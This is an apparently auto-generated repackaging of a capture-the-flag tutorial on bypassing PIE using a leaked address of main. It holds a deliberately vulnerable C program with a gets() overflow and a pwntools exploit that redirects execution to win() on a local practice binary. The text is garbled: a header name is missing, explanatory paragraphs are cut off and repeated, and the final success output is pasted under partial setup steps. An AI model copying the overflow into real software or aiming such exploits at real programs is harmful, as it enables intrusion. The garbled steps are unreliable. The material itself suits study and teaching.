# PIE Bypass with Given Leak

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D4DA703DEB50474C`
> Repository: ir0nstone/cybersec-notes
> Original path: binexp/stack/pie/pie-exploit.md
> Source: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/stack/pie/pie-exploit.md
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

From the leak address of main, we were able to calculate the base address of the binary. From this we could then calculate the address of win and call it. And one thing I would like to point out is how _simple_ this exploit is. Look - it's 10 lines of code, at least half of which is scaffolding and setup.

## Concept

Let's just run the script to make sure it's the right one :D Yup, and as we expected, it prints the location of main.

## Objective

Reproduce the documented solution for PIE Bypass with Given Leak and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- The Source
- Analysis
- Exploitation
- Exploitation (command 2)

## Tools

python, pwntools, file

## Phases

### exploitation: The Source

{% file src="../../../.gitbook/assets/pie-32.zip" caption="PIE - 32-bit" %} Pretty simple - we print the address of main, which we can read and calculate the base address from. Then, using this, we can calculate the address of win() itself.

```c
#include 

int main() {
    vuln();

    return 0;
}

void vuln() {
    char buffer[20];

    printf("Main Function is at: %lx\n", main);

    gets(buffer);
}

void win() {
    puts("PIE bypassed! Great job :D");
}
```

### analysis: Analysis

Let's just run the script to make sure it's the right one :D Yup, and as we expected, it prints the location of main.

**Expected:** $ ./vuln-32 
Main Function is at: 0x5655d1b9

### exploitation: Exploitation

First, let's set up the script. We create an ELF object, which becomes very useful later on, and start the process. Now we want to take in the main function location. To do this we can simply receive up until it \(and do nothing with that\) and then read it. {% hint style="info" %} Since we received the entire line except for the address, only the address will come up with p.recvline(). {% endhint %} Now we'll use the ELF object we created earlier and set its base address. The sym dictionary ret

```python
from pwn import *

elf = context.binary = ELF('./vuln-32')
p = process()
```

**Expected:** [*] 'vuln-32'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      PIE enabled
[+] Starting local process 'vuln-32': pid 4617
PIE bypassed! Great job :D

### exploitation: Exploitation (command 2)

First, let's set up the script. We create an ELF object, which becomes very useful later on, and start the process. Now we want to take in the main function location. To do this we can simply receive up until it \(and do nothing with that\) and then read it. {% hint style="info" %} Since we received the entire line except for the address, only the address will come up with p.recvline(). {% endhint %} Now we'll use the ELF object we created earlier and set its base address. The sym dictionary ret

```python
p.recvuntil('at: ')
main = int(p.recvline(), 16)
```

**Expected:** [*] 'vuln-32'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      PIE enabled
[+] Starting local process 'vuln-32': pid 4617
PIE bypassed! Great job :D

### exploitation: Exploitation (command 3)

First, let's set up the script. We create an ELF object, which becomes very useful later on, and start the process. Now we want to take in the main function location. To do this we can simply receive up until it \(and do nothing with that\) and then read it. {% hint style="info" %} Since we received the entire line except for the address, only the address will come up with p.recvline(). {% endhint %} Now we'll use the ELF object we created earlier and set its base address. The sym dictionary ret

```python
elf.address = main - elf.sym['main']
```

**Expected:** [*] 'vuln-32'
    Arch:     i386-32-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      PIE enabled
[+] Starting local process 'vuln-32': pid 4617
PIE bypassed! Great job :D

### exploitation: Final Exploit

Perform the documented Final Exploit step.

```python
from pwn import *

elf = context.binary = ELF('./vuln-32')
p = process()

p.recvuntil('at: ')
main = int(p.recvline(), 16)

elf.address = main - elf.sym['main']

payload = b'A' * 32
payload += p32(elf.sym['win'])

p.sendline(payload)

print(p.clean().decode('latin-1'))
```

## Source

- Repository: `ir0nstone/cybersec-notes`
- Path: `binexp/stack/pie/pie-exploit.md`
- Commit: `9606cbb4d8cbef2cc7f33cc85e3391d218e576fa`
- URL: https://github.com/ir0nstone/cybersec-notes/blob/9606cbb4d8cbef2cc7f33cc85e3391d218e576fa/binexp/stack/pie/pie-exploit.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
